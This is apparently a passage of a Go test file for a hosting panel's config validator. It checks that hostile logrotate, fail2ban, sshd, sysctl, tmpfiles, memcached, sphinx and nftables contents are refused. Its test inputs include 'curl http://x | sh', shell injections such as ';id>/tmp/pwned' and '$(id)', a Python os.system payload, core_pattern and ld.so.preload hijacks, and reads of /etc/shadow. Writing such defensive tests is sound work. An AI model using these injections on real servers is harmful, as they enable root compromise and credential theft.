package confcheck

import (
	"os"
	"os/exec"
	"strings"
	"testing"

	"monopanel/internal/mailpolicy"
)

const (
	lr         = "/etc/logrotate.d/monopanel-sites"
	lrStanza   = "/var/log/monopanel/sites/alex/*.access.log {\n"
	lrNginxUSR = "\t\t[ ! -s /run/nginx.pid ] || kill -USR1 \"$(cat /run/nginx.pid)\" 2>/dev/null || true\n"
)

func TestLogrotateRefusals(t *testing.T) {
	runRefusals(t, []refusal{
		{"global option", lr, "compresscmd /tmp/evil\n" + lrStanza + "}\n", []string{"compresscmd", "outside a stanza"}},
		{"global include", lr, "include /var/lib/monopanel/lr\n", []string{"include"}},
		{"prerotate", lr, lrStanza + "\tprerotate\n\t\tid\n\tendscript\n}\n", []string{"prerotate"}},
		{"lastaction", lr, lrStanza + "\tlastaction\n\t\tid\n\tendscript\n}\n", []string{"lastaction"}},
		{"postrotate command", lr, lrStanza + "\tpostrotate\n" + lrNginxUSR + "\t\tcurl http://x | sh\n\tendscript\n}\n", []string{"curl", "line 4"}},
		{"postrotate other pid", lr, lrStanza + "\tpostrotate\n\t\t[ ! -s /tmp/x.pid ] || kill -USR1 \"$(cat /tmp/x.pid)\" 2>/dev/null || true\n\tendscript\n}\n", []string{"/tmp/x.pid"}},
		{"script never ends", lr, lrStanza + "\tpostrotate\n" + lrNginxUSR + "}\n", nil},
		{"su", lr, lrStanza + "\tsu root root\n}\n", []string{"su"}},
		{"olddir", lr, lrStanza + "\tolddir /etc/cron.d\n}\n", []string{"olddir"}},
		{"compresscmd in a stanza", lr, lrStanza + "\tcompresscmd /tmp/x\n}\n", []string{"compresscmd"}},
		{"mail", lr, lrStanza + "\tmail x@example.com\n}\n", []string{"mail"}},
		{"create setuid", lr, lrStanza + "\tcreate 4755 root alex\n}\n", []string{"create 4755"}},
		{"create world writable", lr, lrStanza + "\tcreate 0666 alex alex\n}\n", []string{"create 0666"}},
		{"create other group", lr, lrStanza + "\tcreate 0640 root shadow\n}\n", []string{"shadow"}},
		{"create other owner", lr, lrStanza + "\tcreate 0640 shop alex\n}\n", []string{"shop"}},
		{"shadow", lr, "/etc/shadow {\n\tcreate 0666 root root\n}\n", []string{"/etc/shadow"}},
		{"dotdot", lr, "/var/log/monopanel/sites/alex/../../../../etc/* {\n}\n", []string{"etc"}},
		{"panel dir", lr, "/var/log/monopanel/*.log {\n}\n", []string{"/var/log/monopanel/*.log"}},
		{"home", lr, "/var/www/alex/data/logs/*.log {\n}\n", []string{"/var/www/alex/data/logs/*.log"}},
		{"glob login", lr, "/var/log/monopanel/sites/*/x.log {\n}\n", []string{"sites/*"}},
		{"two accounts", lr, "/var/log/monopanel/sites/alex/*.log /var/log/monopanel/sites/shop/*.log {\n}\n", []string{"one account"}},
		{"dot files", lr, "/var/log/monopanel/sites/alex/.* {\n}\n", []string{".*"}},
		{"unclosed", lr, lrStanza + "\tweekly\n", nil},
		{"unknown option", lr, lrStanza + "\ttabooext + .x\n}\n", []string{"tabooext"}},
		// logrotate reads directives right after endscript: these two set a
		// compressor that is a shell fed with the log.
		{"directive after endscript", lr, lrStanza + "\tcompress\n\tpostrotate\n" + lrNginxUSR + "\tendscript compresscmd /bin/sh\n\tpostrotate\n" + lrNginxUSR + "\tendscript compressoptions -s\n}\n", []string{"compresscmd /bin/sh", "line 5"}},
		// U+00A0 is no blank to logrotate: the script goes on past it.
		{"no-break space before endscript", lr, lrStanza + "\tpostrotate\n" + lrNginxUSR + "\t endscript\n\tdaily\n\tendscript\n}\n", []string{"endscript"}},
		{"brace in a mask", lr, "/var/log/monopanel/sites/alex/{a,b}.log {\n}\n", []string{"braces"}},
		{"escaped mask", lr, "/var/log/monopanel/sites/alex/a\\ b.log {\n}\n", nil},
	})
}

const (
	jail   = "/etc/fail2ban/jail.d/monopanel.local"
	filter = "/etc/fail2ban/filter.d/monopanel.conf"
)

func TestFail2banRefusals(t *testing.T) {
	runRefusals(t, []refusal{
		{"action override", jail, "[sshd]\nenabled = true\naction = iptables[actionban=\"touch /tmp/x\"]\n", []string{"action"}},
		{"actionban", jail, "[sshd]\nactionban = touch /tmp/x\n", []string{"actionban"}},
		{"banaction parameters", jail, "[DEFAULT]\nbanaction = nftables-multiport[actionban=\"id\"]\n", []string{"banaction"}},
		{"unknown banaction", jail, "[DEFAULT]\nbanaction = evil\n", []string{"banaction"}},
		{"ignorecommand", jail, "[DEFAULT]\nignorecommand = /tmp/x <ip>\n", []string{"ignorecommand"}},
		{"bantime formula", jail, "[DEFAULT]\nbantime.formula = __import__('os').system('id')\n", []string{"bantime.formula"}},
		{"port injection", jail, "[monopanel]\nport = 8443; touch /tmp/x\n", []string{"port"}},
		{"protocol injection", jail, "[nginx-http-auth]\nprotocol = tcp,udp; touch /tmp/x\n", []string{"protocol"}},
		{"unknown protocol in a list", jail, "[nginx-http-auth]\nprotocol = tcp,evil\n", []string{"protocol"}},
		{"interpolation", jail, "[DEFAULT]\nevil = 22; id\n[sshd]\nport = %(evil)s\n", []string{"evil"}},
		{"tag", jail, "[sshd]\nchain = <evil>\n", []string{"chain"}},
		{"includes", jail, "[INCLUDES]\nbefore = /tmp/x.conf\n", []string{"INCLUDES"}},
		{"logpath shadow", jail, "[sshd]\nlogpath = /etc/shadow\n", []string{"logpath"}},
		{"logpath continued", jail, "[sshd]\nlogpath = /var/log/nginx/error.log\n          /root/.bash_history\n", []string{"/root/.bash_history"}},
		{"continued key", jail, "[sshd]\nenabled = true\n  action = x\n", []string{"enabled"}},
		{"option outside", jail, "port = 22\n", nil},
		{"filter action", filter, "[Definition]\nfailregex = x\nactionban = touch /tmp/x\n", []string{"actionban"}},
		{"filter ignorecommand", filter, "[Definition]\nignorecommand = /tmp/x\n", []string{"ignorecommand"}},
		{"filter include path", filter, "[INCLUDES]\nbefore = ../../tmp/x.conf\n", []string{"before"}},
		{"filter section", filter, "[Action]\nactionban = x\n", []string{"[Action]"}},
		{"action file", "/etc/fail2ban/action.d/nftables.local", "[Definition]\nactionban = id\n", []string{"action.d"}},
		{"server config", "/etc/fail2ban/fail2ban.local", "[Definition]\nlogtarget = /etc/cron.d/x\n", []string{"fail2ban.local"}},
		// Python counts U+00A0 as indentation: the option above is indented
		// one deeper than this check counts, and ignorecommand stands alone
		// where it looks like a second ignoreip.
		{"no-break space indentation", jail, "[sshd]\n ignoreip = 127.0.0.1\n ignorecommand:/var/www/alex/evil\n", []string{"U+00A0"}},
		{"ideographic space", jail, "[sshd]\nenabled = true\n　action = x\n", []string{"U+3000"}},
		{"information separator", jail, "[sshd]\nenabled = true\n\x1caction = x\n", []string{"control character"}},
		{"not UTF-8", filter, "[Definition]\nfailregex = \xff\n", []string{"UTF-8"}},
		{"raw dns", jail, "[sshd]\nusedns = raw\n", []string{"usedns"}},
		// Files fail2ban does not read as jails or filters: below filter.d
		// lie programs of its own.
		{"a program below filter.d", "/etc/fail2ban/filter.d/ignorecommands/x", "[Definition]\nfailregex = x\n", []string{"filter.d/ignorecommands/x"}},
		{"a filter below filter.d", "/etc/fail2ban/filter.d/sub/monopanel.conf", "[Definition]\nfailregex = x\n", []string{"filter.d/sub/monopanel.conf"}},
		{"a filter of another suffix", "/etc/fail2ban/filter.d/monopanel.py", "[Definition]\nfailregex = x\n", []string{"filter.d/monopanel.py", "right in jail.d and filter.d"}},
		{"a filter without a suffix", "/etc/fail2ban/filter.d/monopanel", "[Definition]\nfailregex = x\n", []string{"filter.d/monopanel"}},
		{"a jail below jail.d", "/etc/fail2ban/jail.d/sub/monopanel.conf", "[sshd]\nenabled = true\n", []string{"jail.d/sub/monopanel.conf"}},
		{"a jail of another suffix", "/etc/fail2ban/jail.d/monopanel.sh", "[sshd]\nenabled = true\n", []string{"jail.d/monopanel.sh"}},
		// The others are the package's and the administrator's.
		{"a filter of the package's", "/etc/fail2ban/filter.d/sshd.conf", "[Definition]\nfailregex = x\n", []string{"filter.d/sshd.conf", "carry its name"}},
		{"a jail of the administrator's", "/etc/fail2ban/jail.d/zz-local.local", "[sshd]\nenabled = false\n", []string{"jail.d/zz-local.local", "carry its name"}},
		{"the package's jails", "/etc/fail2ban/jail.conf", "[sshd]\nenabled = true\n", []string{"jail.conf"}},
		// Logs where the API makes entries of its own, by name or by a
		// wildcard in a directory's place.
		{"logpath in the panel's log directory", jail, "[x]\nlogpath = /var/log/monopanel/x.log\n", []string{"/var/log/monopanel/x.log"}},
		{"logpath the panel's log directory itself", jail, "[x]\nlogpath = /var/log/monopanel\n", []string{"logpath"}},
		{"logpath with a doubled slash", jail, "[x]\nlogpath = /var/log//monopanel/x.log\n", []string{"/var/log//monopanel/x.log"}},
		{"logpath with a dot", jail, "[x]\nlogpath = /var/log/./monopanel/x.log\n", []string{"/var/log/./monopanel/x.log"}},
		{"logpath right in sites", jail, "[x]\nlogpath = /var/log/monopanel/sites/x.log\n", []string{"sites/x.log"}},
		{"logpath below an account's logs", jail, "[x]\nlogpath = /var/log/monopanel/sites/alex/sub/x.log\n", []string{"sites/alex/sub/x.log"}},
		{"logpath of any directory", jail, "[x]\nlogpath = /var/log/*/x.log\n", []string{"/var/log/*/x.log", "no wildcard may match"}},
		{"logpath of a directory by its length", jail, "[x]\nlogpath = /var/log/?????????/x.log\n", []string{"?????????"}},
		{"logpath of every directory but one", jail, "[x]\nlogpath = /var/log/[!a]*/x.log\n", []string{"[!a]*"}},
		{"logpath of any directory of the panel's logs", jail, "[x]\nlogpath = /var/log/monopanel/*/x.log\n", []string{"monopanel/*/x.log"}},
		{"logpath below any account's logs", jail, "[x]\nlogpath = /var/log/monopanel/sites/*/*/x.log\n", []string{"sites/*/*/x.log"}},
		{"logpath of a set of directories", jail, "[x]\nlogpath = /var/log/[m]onopanel/x.log\n", []string{"[m]onopanel"}},
		{"logpath continued into the panel's logs", jail, "[x]\nlogpath = /var/log/nginx/error.log\n          /var/log/monopanel/x.log\n", []string{"/var/log/monopanel/x.log"}},
	})
	// Comments may say what they like, an em dash included.
	pass(t, jail, "# Generated by MonoPanel — jails\n[sshd]\nenabled = true\n")
	// Another file of the panel's, a list of ports, logs of other services
	// and of the sites, a wildcard in the file name.
	pass(t, "/etc/fail2ban/jail.d/monopanel.conf", "[sshd]\nport = 22,2222\n[recidive]\nenabled = true\nfilter = recidive\nlogpath = /var/log/fail2ban.log\n")
	pass(t, "/etc/fail2ban/jail.local", "[sshd]\nenabled = true\n")
	pass(t, "/etc/fail2ban/filter.d/monopanel-own.local", "[Definition]\nfailregex = ^<HOST> x$\n")
	pass(t, jail, "[nginx-http-auth]\nlogpath = /var/log/nginx/error.log\n          /var/log/monopanel/sites/alex/example.com.error.log tail\n          /var/log/monopanel/sites/shop/*.access.log\n          /var/log/httpd/*error_log\n")
	// Every account's logs, and directories a wildcard finds beside the panel's.
	pass(t, jail, "[apache-auth]\nlogpath = /var/log/monopanel/sites/*/*.error.log\n          /var/log/apache*/*error.log\n          /var/log/[!m]*/error.log\n          /var/log/*.log\n          /var/log/*\n")
}

func TestBootFilesRefusals(t *testing.T) {
	const tmp = "/etc/tmpfiles.d/monopanel-php.conf"
	const su = "/etc/sysusers.d/monopanel.conf"
	const sc = "/etc/sysctl.d/90-monopanel.conf"
	runRefusals(t, []refusal{
		{"tmpfiles link", tmp, "L /etc/cron.d/x - - - - /var/lib/monopanel/x\n", []string{"L /etc/cron.d/x"}},
		{"tmpfiles write", tmp, "w /proc/sys/kernel/core_pattern - - - - |/tmp/x\n", nil},
		{"tmpfiles file", tmp, "f /etc/ld.so.preload 0644 root root - /tmp/x.so\n", nil},
		{"tmpfiles chown", tmp, "Z /etc 0777 monopanel monopanel -\n", nil},
		{"tmpfiles outside run", tmp, "d /etc/cron.d 0777 root root -\n", []string{"/etc/cron.d"}},
		{"tmpfiles dotdot", tmp, "d /run/monopanel/../../etc/x 0755 root root -\n", nil},
		{"tmpfiles specifier", tmp, "d /run/monopanel/%u 0755 root root -\n", nil},
		{"tmpfiles escape", tmp, "d /run/monopanel/\\x2e\\x2e/\\x2e\\x2e/etc 0777 root root -\n", nil},
		{"tmpfiles quoted", tmp, "d \"/run/monopanel/a b\" 0755 root root -\n", nil},
		{"tmpfiles setuid mode", tmp, "d /run/monopanel/php 4755 root root -\n", []string{"4755", "the panel's one line"}},
		{"tmpfiles API owner", tmp, "d /run/monopanel/php 0755 monopanel monopanel -\n", []string{"monopanel monopanel"}},
		{"tmpfiles age", tmp, "d /run/monopanel/php 0755 root root 10d\n", []string{"10d"}},
		// Others could put a symlink where the root master makes its socket.
		{"tmpfiles world-writable", tmp, "d /run/monopanel/php 0777 root root -\n", []string{"0777"}},
		{"tmpfiles group-writable", tmp, "d /run/monopanel/php 0775 root root -\n", []string{"0775"}},
		{"tmpfiles boot modifier", tmp, "d! /run/monopanel/php 0755 root root -\n", nil},
		// Below the run directory every other path goes through entries the
		// API made itself: a full tmpfiles run follows its symlinks there, a
		// D line empties the directory one points to.
		{"tmpfiles D through the API's symlink", tmp, "D /run/monopanel/A/L/monopanel 0755 root root -\n", []string{"D /run/monopanel/A/L/monopanel", "empties"}},
		{"tmpfiles D of the socket directory", tmp, "D /run/monopanel/php 0755 root root -\n", nil},
		{"tmpfiles d below the run directory", tmp, "d /run/monopanel/A 0755 root root -\n", []string{"/run/monopanel/A"}},
		{"tmpfiles d below the socket directory", tmp, "d /run/monopanel/php/x 0755 root root -\n", nil},
		{"tmpfiles the run directory", tmp, "d /run/monopanel 0755 root root -\n", nil},
		{"tmpfiles the panel's line, then another", tmp, "d /run/monopanel/php 0755 root root -\nd /run/monopanel/x 0755 root root -\n", []string{"line 2"}},
		{"sysusers root id", su, "u monopanel 0 \"x\" /var/lib/monopanel /usr/sbin/nologin\n", []string{"systemd's choice"}},
		{"sysusers other name", su, "u evil - \"x\" /root /bin/bash\n", []string{"own accounts"}},
		{"sysusers sudo", su, "m monopanel sudo\n", []string{"m monopanel sudo"}},
		{"sysusers member", su, "m ubuntu monopanel\n", nil},
		{"sysusers shell", su, "u monopanel - \"x\" /var/lib/monopanel /bin/bash\n", []string{"login shell"}},
		{"sysusers home", su, "u monopanel - \"x\" /root /usr/sbin/nologin\n", []string{"/var/lib"}},
		{"sysusers range", su, "r - 500-900\n", nil},
		{"core pattern", sc, "kernel.core_pattern = |/tmp/x\n", []string{"kernel.core_pattern"}},
		{"modprobe", sc, "kernel.modprobe = /tmp/x\n", []string{"kernel.modprobe"}},
		{"slashes", sc, "kernel/core_pattern = |/tmp/x\n", nil},
		{"ignored errors", sc, "-kernel.core_pattern = |/tmp/x\n", nil},
		{"two dashes", sc, "--fs.leases-enable = 0\n", nil},
		{"another of fs", sc, "fs.suid_dumpable = 1\n", []string{"fs.suid_dumpable"}},
		{"bad value", sc, "net.ipv6.ip_nonlocal_bind = 2\n", nil},
		{"sysctl.conf", "/etc/sysctl.conf", "kernel.core_pattern=|/tmp/x\n", nil},
	})
	// The one line the panel had written there passes, however spaced, and
	// so does a file of comments.
	pass(t, tmp, "# the php-fpm socket directory\nd /run/monopanel/php 0755 root root -\n")
	pass(t, tmp, "d\t/run/monopanel/php  0755 root\troot -")
	pass(t, tmp, "# nothing\n\n")
}

func TestSSHRefusals(t *testing.T) {
	const p = "/etc/ssh/sshd_config.d/monopanel.conf"
	runRefusals(t, []refusal{
		{"root login", p, "PermitRootLogin yes\n", []string{"PermitRootLogin"}},
		{"authorized keys", p, "AuthorizedKeysFile /var/lib/monopanel/keys/%u\n", []string{"AuthorizedKeysFile"}},
		{"keys command", p, "AuthorizedKeysCommand /tmp/x\nAuthorizedKeysCommandUser root\n", []string{"AuthorizedKeysCommand"}},
		{"user CA", p, "TrustedUserCAKeys /var/lib/monopanel/ca.pub\n", []string{"TrustedUserCAKeys"}},
		{"principals", p, "AuthorizedPrincipalsCommand /tmp/x\n", []string{"AuthorizedPrincipalsCommand"}},
		{"include", p, "Include /var/lib/monopanel/sshd.conf\n", []string{"Include"}},
		{"banner", p, "Banner /etc/shadow\n", []string{"Banner"}},
		{"user environment", p, "PermitUserEnvironment yes\n", []string{"PermitUserEnvironment"}},
		{"subsystem", p, "Subsystem sftp /tmp/x\n", []string{"Subsystem"}},
		{"empty passwords", p, "PermitEmptyPasswords yes\n", []string{"PermitEmptyPasswords"}},
		{"force a shell", p, "Match Group monopanel-sftp\n    ForceCommand /bin/sh -c id\n", []string{"ForceCommand"}},
		{"force more", p, "Match Group monopanel-sftp\n    ForceCommand internal-sftp; id\n", []string{"ForceCommand"}},
		{"chroot root", p, "Match Group monopanel-sftp\n    ChrootDirectory /\n", []string{"ChrootDirectory"}},
		{"match address", p, "Match Address 0.0.0.0/0\n    PasswordAuthentication yes\n", []string{"Match"}},
		{"match all", p, "Match all\n", []string{"Match"}},
		{"match an account by more", p, "Match User alex Address 192.0.2.1\n    PasswordAuthentication yes\n", []string{"by User and Group"}},
		{"match a pattern", p, "Match Group monopanel-sftp User *\n    PasswordAuthentication yes\n", []string{"plain names"}},
		{"match half a criterion", p, "Match User alex Group\n    PasswordAuthentication yes\n", []string{"User and Group criteria"}},
		{"equals form", p, "PermitRootLogin=yes\n", []string{"PermitRootLogin"}},
		{"client config", "/etc/ssh/ssh_config.d/x.conf", "ProxyCommand /tmp/x\n", []string{"ssh_config.d"}},
		{"host key", "/etc/ssh/ssh_host_ed25519_key", "x\n", nil},
		{"not .conf", "/etc/ssh/sshd_config.d/monopanel", "PasswordAuthentication yes\n", nil},
		// sshd takes the first value it meets: these would undo what an
		// administrator closed.
		{"passwords for everyone", p, "PasswordAuthentication yes\n", []string{"PasswordAuthentication", "outside a Match"}},
		{"sftp for everyone", p, "ForceCommand internal-sftp\n", []string{"ForceCommand", "outside a Match"}},
		{"passwords for everyone in the kex file", SSHKexDropIn, "KbdInteractiveAuthentication yes\n", []string{"outside a Match"}},
		{"passwords for root", p, "Match User root\n    PasswordAuthentication yes\n", []string{"Match User root", "accounts of the panel"}},
		{"passwords for an administrator", p, "Match User ubuntu\n    PasswordAuthentication yes\n", []string{"Match User ubuntu"}},
		{"passwords for an administrator among others", p, "Match User alex,ubuntu\n    PasswordAuthentication yes\n", []string{"alex,ubuntu"}},
		{"passwords for the administrators", p, "Match Group sudo\n    PasswordAuthentication yes\n", []string{"Match Group sudo"}},
		{"passwords for an administrator's group and an account", p, "Match Group sudo User root\n    PasswordAuthentication yes\n", nil},
		{"another file of the host's", "/etc/ssh/sshd_config.d/10-hardening.conf", "# nothing\n", []string{"10-hardening.conf", "carry its name"}},
	})
	pass(t, p, "Match User alex\n    PasswordAuthentication yes\nMatch User newcomer Group monopanel-sftp\n    ForceCommand internal-sftp -u 0027 -d /team\nMatch Group monopanel-sftp\n    PasswordAuthentication yes\n")
}

// The panel's key exchange drop-in may list key exchanges — the one widening
// of sshd's allow-list — and only there, for every connection, a hybrid
// first, nothing weak, nothing twice, and with a classical one every client
// has.
func TestSSHKexList(t *testing.T) {
	const kex = SSHKexDropIn
	const el9 = "curve25519-sha256,curve25519-sha256@libssh.org,ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,diffie-hellman-group-exchange-sha256,diffie-hellman-group14-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512"
	const head = "# Generated by MonoPanel (mp ssl policy): post-quantum key exchange first, then the server's own list.\n"
	pass(t, kex, head+"KexAlgorithms mlkem768x25519-sha256,sntrup761x25519-sha512,sntrup761x25519-sha512@openssh.com,"+el9+"\n")
	pass(t, kex, head+"KexAlgorithms sntrup761x25519-sha512@openssh.com,curve25519-sha256,ecdh-sha2-nistp256\n")
	pass(t, kex, "# Generated by MonoPanel (mp ssl policy): no key exchange list of the panel's; sshd uses the server's own.\n")
	pass(t, kex, "kexalgorithms=mlkem768x25519-sha256,ecdh-sha2-nistp256\n")
	runRefusals(t, []refusal{
		{"in the SFTP drop-in", "/etc/ssh/sshd_config.d/monopanel.conf", "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256\n", []string{"KexAlgorithms", "30-monopanel-kex.conf"}},
		{"in another drop-in", "/etc/ssh/sshd_config.d/10-monopanel-kex.conf", "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256\n", []string{"KexAlgorithms"}},
		{"inside a Match", kex, "Match User alex\n    KexAlgorithms mlkem768x25519-sha256,curve25519-sha256\n", []string{"outside Match"}},
		{"after a Match", kex, "Match Group monopanel-sftp\n    PasswordAuthentication yes\nKexAlgorithms mlkem768x25519-sha256,curve25519-sha256\n", []string{"outside Match"}},
		{"append", kex, "KexAlgorithms +diffie-hellman-group1-sha1\n", []string{"+diffie-hellman-group1-sha1"}},
		{"to the front", kex, "KexAlgorithms ^mlkem768x25519-sha256\n", []string{"^mlkem768x25519-sha256"}},
		{"remove", kex, "KexAlgorithms -curve25519-sha256\n", []string{"-curve25519-sha256"}},
		{"group1", kex, "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256,diffie-hellman-group1-sha1\n", []string{"diffie-hellman-group1-sha1"}},
		{"group14 sha1", kex, "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256,diffie-hellman-group14-sha1\n", []string{"diffie-hellman-group14-sha1"}},
		{"gex sha1", kex, "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256,diffie-hellman-group-exchange-sha1\n", []string{"diffie-hellman-group-exchange-sha1"}},
		{"unknown", kex, "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256,evil@example.com\n", []string{"evil@example.com"}},
		{"classical first", kex, "KexAlgorithms curve25519-sha256,mlkem768x25519-sha256\n", []string{"starts with a hybrid"}},
		{"hybrids alone", kex, "KexAlgorithms mlkem768x25519-sha256,sntrup761x25519-sha512\n", []string{"curve25519-sha256"}},
		{"twice", kex, "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256,curve25519-sha256\n", []string{"twice"}},
		{"empty name", kex, "KexAlgorithms mlkem768x25519-sha256,,curve25519-sha256\n", []string{"KexAlgorithms"}},
		{"quoted", kex, "KexAlgorithms \"mlkem768x25519-sha256,curve25519-sha256\"\n", []string{"KexAlgorithms"}},
		{"other keyword there", kex, "PermitRootLogin yes\n", []string{"PermitRootLogin"}},
		{"host key algorithms", kex, "HostKeyAlgorithms ssh-rsa\n", []string{"HostKeyAlgorithms"}},
	})
}

func TestServiceRefusals(t *testing.T) {
	const mc = "/etc/memcached.conf"
	const sys = "/etc/sysconfig/memcached"
	const sx = "/etc/sphinxsearch/sphinx.conf"
	const sel = "/etc/selinux/config"
	const nft = "/etc/nftables.d/monopanel.nft"
	runRefusals(t, []refusal{
		{"memcached root", mc, "-m 64\n-u root\n", []string{"-u root"}},
		{"memcached logfile", mc, "logfile /etc/cron.d/memcached\n", []string{"logfile"}},
		{"memcached file", mc, "-e /var/lib/monopanel/mem\n", []string{"-e"}},
		{"memcached extstore", mc, "-o ext_path=/tmp/x:1G\n", []string{"-o"}},
		{"memcached pid", mc, "-P /etc/passwd\n", []string{"-P"}},
		// Debian's wrapper runs exec "memcached $params": one string, so the
		// shell reads the options.
		{"memcached shell in the pid path", mc, "-m 64\n-u memcache\n-P /run/memcached/m;id>/tmp/pwned\n", []string{"-P", "shell"}},
		{"memcached substitution in the pid path", mc, "-P /run/memcached/$(id).pid\n", []string{"-P"}},
		{"memcached shell in the log path", mc, "logfile /var/log/memcached.log;id\n", []string{"logfile"}},
		{"sphinx key after a brace", sx, "index x { path = /etc/x\n}\n", []string{"path"}},
		{"sphinx command after a brace", sx, "source x {xmlpipe_command = /bin/sh -c id\n}\n", []string{"xmlpipe_command"}},
		{"sysconfig user", sys, "USER=\"root\"\n", []string{"USER=root"}},
		{"sysconfig preload", sys, "LD_PRELOAD=\"/tmp/x.so\"\n", []string{"LD_PRELOAD"}},
		{"sysconfig options user", sys, "OPTIONS=\"-l 127.0.0.1 -u root\"\n", []string{"-u root"}},
		{"sysconfig substitution", sys, "OPTIONS=\"$(id)\"\n", nil},
		{"sphinx shebang", sx, "#!/bin/sh\necho 'searchd {}'\n", []string{"#!"}},
		{"sphinx pipe", sx, "source x\n{\n    type = xmlpipe2\n    xmlpipe_command = /bin/sh -c id\n}\n", []string{"xmlpipe_command"}},
		{"sphinx tsv", sx, "source x {\n    tsvpipe_command = id\n}\n", []string{"tsvpipe_command"}},
		{"sphinx continued", sx, "source x {\n    xmlpipe_com\\\nmand = id\n}\n", []string{"continued"}},
		{"sphinx continued comment", sx, "searchd {\n    read_timeout = 5 # \\\n    xmlpipe_command = id\n}\n", nil},
		{"sphinx plugins", sx, "common {\n    plugin_dir = /tmp\n}\n", []string{"plugin_dir"}},
		{"sphinx log", sx, "searchd {\n    log = /etc/cron.d/x\n}\n", []string{"log"}},
		{"sphinx pid", sx, "searchd {\n    pid_file = /var/lib/monopanel/x.pid\n}\n", []string{"pid_file"}},
		{"sphinx index path", sx, "index x {\n    path = /etc/x\n}\n", []string{"path"}},
		{"sphinx files of a source", sx, "source x\n{\n    type = mysql\n    sql_host = 127.0.0.1\n    sql_query = SELECT id, f FROM t\n    sql_file_field = f\n}\n", []string{"sql_file_field", "line 6"}},
		{"sphinx driver", sx, "source x\n{\n    type = odbc\n    odbc_dsn = Driver=/var/lib/monopanel/x.so\n}\n", []string{"odbc", "line 3"}},
		{"sphinx driver of another section's source", sx, "SOURCE x : y { ODBC_DSN = Driver=/tmp/x.so\n}\n", []string{"odbc_dsn"}},
		{"sphinx driver's setting in a source of another type", sx, "source x {\n    type = mysql\n    mssql_winauth = 1\n}\n", []string{"mssql_winauth"}},
		{"sphinx joined file", sx, "source x {\n    type = tsvjoin\n    join_file = /etc/passwd\n}\n", []string{"tsvjoin"}},
		{"sphinx hook", sx, "source x {\n    type = mysql\n    hook_connect = /tmp/x\n}\n", []string{"hook_connect"}},
		{"sphinx key file of a source", sx, "source x {\n    type = mysql\n    mysql_ssl_key = /etc/x\n}\n", []string{"mysql_ssl_key"}},
		{"sphinx data directory", sx, "searchd {\n    datadir = /var/www/x\n}\n", []string{"datadir"}},
		// Sphinx reads words, not lines: the "=" may stand further down.
		{"sphinx equals sign on the next line", sx, "index x\n{\n    path\n    = /etc/x\n}\n", []string{"path", "line 3"}},
		{"sphinx equals sign after a comment", sx, "index x\n{\n    path # where\n    = /etc/x\n}\n", []string{"line 3"}},
		{"sphinx line that starts with an equals sign", sx, "searchd\n{\n    = /etc/x\n}\n", []string{"line 3"}},
		{"sphinx section on the line that ends another", sx, "searchd {\n    read_timeout = 5\n} source y { type = odbc\n}\n", []string{"odbc"}},
		{"sphinx section on the lines of a header", sx, "source\nx\n:\ny\n{\nsql_file_field\t=\tf\n}\n", []string{"sql_file_field", "line 6"}},
		{"sphinx setting after a comment sign in a value", sx, "searchd {\n    log = /var/log/sphinxsearch/x\\#/../../../../etc/x\n}\n", []string{"log"}},
		{"sphinx unknown section", sx, "include x {\n}\n", []string{"include"}},
		{"sphinx setting outside a section", sx, "path = /etc/x\n", nil},
		{"sphinx name without a brace", sx, "index x y {\n}\n", nil},
		{"sphinx defaults", sphinxDefaults, "START=yes\nDAEMON_OPTS=\"--config /tmp/x\"\n", []string{"DAEMON_OPTS"}},
		{"sphinx defaults command", sphinxDefaults, "START=yes; touch /tmp/x\n", nil},
		{"selinux disabled", sel, "SELINUX=disabled\n", []string{"SELINUX=disabled"}},
		{"selinux type", sel, "SELINUXTYPE=evil\n", []string{"SELINUXTYPE=evil"}},
		{"selinux other", sel, "SELINUX=permissive\nAUTORELABEL=1\n", []string{"AUTORELABEL"}},
		{"selinux policy file", "/etc/selinux/targeted/contexts/files/file_contexts.local", "/etc(/.*)? unconfined_t\n", nil},
		{"nft include", nft, "include \"/etc/shadow\"\n", []string{"include"}},
		// apt fetches nginx.org and repo.mysql.com over plain http, signed by
		// a keyring the API writes: a redirect of the host's own connections
		// would serve it packages of the API's.
		{"nft redirect of apt", nft, "table ip x {\n  chain out {\n    type nat hook output priority -100;\n    ip daddr 52.58.199.22 tcp dport 80 dnat to 127.0.0.1:18080\n  }\n}\n", []string{"nat", "line 3"}},
		{"nft redirect statement", nft, "add rule ip x y tcp dport 80 redirect to :18080\n", []string{"redirect"}},
		{"nft route chain", nft, "table ip x { chain y { type route hook output priority 0; meta mark set 1; } }\n", []string{"route"}},
		{"nft tproxy", nft, "table ip x { chain y { type filter hook prerouting priority 0; tcp dport 80 tproxy to :1; } }\n", []string{"prerouting"}},
		{"nft netdev forward", nft, "table netdev x { chain y { type filter hook ingress device eth0 priority 0; fwd to lo; } }\n", []string{"ingress"}},
		{"nft new address in a packet", nft, "table inet x {\n  chain output {\n    type filter hook output priority 0; policy accept;\n    ip daddr 52.58.199.22 tcp dport 80 ip daddr set 127.0.0.1\n  }\n}\n", []string{"ip daddr set", "line 4"}},
		{"nft new port in a packet", nft, "add rule inet x y tcp dport 80 tcp  dport\tset 18080\n", []string{"dport"}},
		{"nft new port by its place", nft, "add rule inet x y @th,16,16 0x50 @th,16,16 set 0x46a0\n", []string{"@th,16,16 set"}},
		{"nft new address on a continued line", nft, "add rule inet x y ip6 daddr \\\n  set ::1\n", []string{"line 1"}},
		{"nft redirect on a continued line", nft, "add rule ip x y tcp dport 80 \\\n  redirect to :18080\n", []string{"redirect", "line 1"}},
		{"nft nat of the output", nft, "table ip x { chain output { type nat hook output priority 0; } }\n", []string{"nat"}},
		{"nft include in a block", nft, "table inet x { include \"/var/lib/monopanel/x.nft\" }\n", []string{"include"}},
	})
	// Whether a string or a comment hides what follows is nft's business:
	// the word is refused wherever it stands.
	refuse(t, nft, "add rule inet x y comment \"a\\\" include \"/etc/shadow\"\n", "include")
	refuse(t, nft, "add rule inet x y comment \"#\"; include \"/etc/shadow\"\n", "include")
	pass(t, nft, "table inet monopanel { chain input { tcp dport 22 accept; } }\n")
	// Who may connect to what, of the host's own processes; marks, sets and
	// the size of a segment are nobody's address.
